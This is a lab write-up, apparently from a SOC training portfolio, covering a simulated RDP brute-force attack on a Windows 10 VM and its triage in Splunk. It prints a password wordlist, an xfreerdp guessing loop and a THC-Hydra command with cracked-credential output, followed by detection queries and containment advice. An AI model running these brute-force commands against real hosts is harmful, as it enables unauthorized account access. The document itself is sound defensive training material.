# 02 — Live Attack 1: RDP Brute Force & SOC L1 Triage

## Scenario Overview
This exercise simulates an external password-guessing attack against an exposed Remote Desktop Protocol (RDP, TCP `3389`) service on `WIN10` (`192.168.56.101`), followed by full SOC L1 triage, timeline analysis, Sysmon correlation, and incident classification in Splunk Enterprise.

- **MITRE ATT&CK Mapping:** `T1110.001` (Brute Force: Password Guessing), `T1021.001` (Remote Desktop Protocol), `T1078` (Valid Accounts)
- **Verdict:** **True Positive — Confirmed Account Compromise**

---

## 1. Target & Attacker Preparation

### 1.1 Enabling RDP on `WIN10`
Remote Desktop was enabled via **Settings → System → Remote Desktop** on `WIN10`, and the Host-Only IP (`192.168.56.101`) was confirmed via `ipconfig`.

![Windows 10 Remote Desktop Enabled](../assets/images/06-rdp-enabled-win10.png)

### 1.2 Wordlist Creation on Kali Linux
A compact custom password list was created to keep brute-force telemetry focused and measurable:

```bash
cat << 'EOF' > ~/passwords.txt
123456
admin
qwerty
letmein
welcome1
P@ssword
password123
Summer2026!
test
EOF
```

---

## 2. Attack Execution (Kali Linux)

### 2.1 Preliminary Verification Loop (`xfreerdp`)
A quick authentication-only loop was first run to validate RDP responses and event generation (`4625` vs `4624`):

```bash
for pass in $(cat ~/passwords.txt); do
  printf "[*] Testing password: %-15s -> " "$pass"
  timeout 5 xfreerdp /v:192.168.56.101 /u:testuser /p:"$pass" /cert:ignore +auth-only 2>&1 \
    | grep -q "LOGON_FAILURE" && echo "FAIL (4625)" || echo "SUCCESS! (4624)"
done
```

![xfreerdp Verification Loop Output](../assets/images/07-xfreerdp-test.png)

### 2.2 Live Brute Force Attack (THC-Hydra)
The live brute-force attack was launched with THC-Hydra (`v9.7`) against TCP `3389`:

```bash
hydra -l testuser -P ~/passwords.txt rdp://192.168.56.101 -t 2 -V
```

*(Also tested with `-t 4` concurrency during lab runs.)*

**Result:** Hydra iterated through the dictionary between `14:09:42` and `14:09:51` local time (`13:09:42–13:09:51 UTC`) and successfully compromised the account:
```text
[3389][rdp] host: 192.168.56.101   login: testuser   password: test
1 of 1 target successfully completed, 1 valid password found
```

![THC-Hydra RDP Brute Force Output](../assets/images/08-hydra-rdp-attack.png)

---

## 3. Detection & SOC L1 Investigation in Splunk

> **Localization Note:** Because `WIN10` runs a Polish Windows 10 installation, native Windows Security fields appear in Splunk with Polish field names (`Nazwa_konta`, `Nazwa_stacji_roboczej`, `Adres_źródłowy_sieci`, `Źródłowy_adres_sieciowy`, `Typ_logowania`).

### 3.1 Step 1 — Attack Aggregation (Source & Targeted Account)
Check whether failed attempts originate from the same workstation/IP and target a single account:

```spl
index=windows EventCode=4625
| fillnull value="BRAK" Nazwa_stacji_roboczej Nazwa_konta
| stats count by Nazwa_stacji_roboczej, Nazwa_konta
```

**Finding:** Concentrated failed logons originating from workstation `kali` targeting `testuser`, with Status `0xC000006D` / SubStatus `0xC000006A` (bad password) over NTLM (`Logon Type 3`).

![Splunk 4625 Event Details](../assets/images/09-splunk-4625-details.png)
![Splunk 4625 Aggregation by Workstation and Account](../assets/images/10-splunk-4625-stats.png)

### 3.2 Step 2 — Attack Timeline & Intensity Spike
Visualize attempt velocity in 10-second buckets to distinguish automated brute force from human typos:

```spl
index=windows EventCode=4625
| timechart span=10s count by Nazwa_stacji_roboczej
```

**Finding:** A sharp vertical spike of failed logon attempts from `kali` compressed into a single 10-second window (`~13:09:43–13:09:50 UTC`), characteristic of automated password guessing.

![Splunk 4625 Timechart Spike](../assets/images/11-splunk-4625-timechart.png)

### 3.3 Step 3 — Sysmon Telemetry Correlation (RDP Network Activity)
Correlate endpoint network telemetry (`EventCode=3`) and process creation (`EventCode=1`) during the attack window:

```spl
index=sysmon host=WIN10 (EventCode=1 OR EventCode=3)
| table _time, EventCode, Image, User, SourceIp, DestinationPort, CommandLine
| sort _time
```

**Finding:** Repeated inbound TCP connections (`EventCode=3`) targeting `DestinationPort=3389` (`ms-wbt-server`) handled by `C:\Windows\System32\svchost.exe` (`PID: 1260`, `NT AUTHORITY\NETWORK SERVICE`) from `192.168.56.1` (VirtualBox Host-Only gateway forwarding Kali traffic).

![Splunk Sysmon Event ID 3 RDP Connections](../assets/images/12-splunk-sysmon-rdp-3389.png)

### 3.4 Step 4 — Proof of Account Compromise (`4625` → `4624`)
Reconstruct the chronological logon sequence for `testuser` to verify whether the brute-force attempt succeeded:

```spl
index=windows (EventCode=4625 OR EventCode=4624) Nazwa_konta="testuser"
| table _time, EventCode, Nazwa_konta, Adres_źródłowy_sieci, Źródłowy_adres_sieciowy, Nazwa_stacji_roboczej, Typ_logowania
| sort _time
```

**Finding:** A rapid sequence of `EventCode=4625` failures from workstation `kali` (`13:09:43.155` to `13:09:48.074 UTC`) immediately preceded a **successful logon (`EventCode=4624`, NTLMv2, Logon Type `3`) at `13:09:48.665 UTC`** from the same attacker workstation.

![Splunk 4625 to 4624 Compromise Proof](../assets/images/13-splunk-4625-to-4624-timeline.png)

---

## 4. SOC L1 Verdict & Containment Recommendations

- **Classification:** True Positive — RDP Brute Force Resulting in Account Compromise
- **MITRE ATT&CK:** `T1110.001` (Password Guessing) + `T1021.001` (RDP) + `T1078` (Valid Accounts)
- **Evidence Summary:**
  - **Target Host:** `WIN10` (`192.168.56.101`)
  - **Compromised Account:** `testuser`
  - **Source:** Workstation `kali` (observed via Host-Only gateway `192.168.56.1`)
  - **Vector:** RDP (`TCP/3389`, NTLM authentication)
  - **Outcome:** Confirmed `EventCode=4624` logon following brute-force `EventCode=4625` burst
- **Recommended Containment & Remediation:**
  1. Immediately reset the password for `testuser` and revoke/log off all active sessions.
  2. Block the attacker source IP and isolate workstation `kali` from the network.
  3. Disable direct RDP exposure from untrusted networks, enforce Network Level Authentication (NLA), implement account lockout policies, and require MFA for remote access.
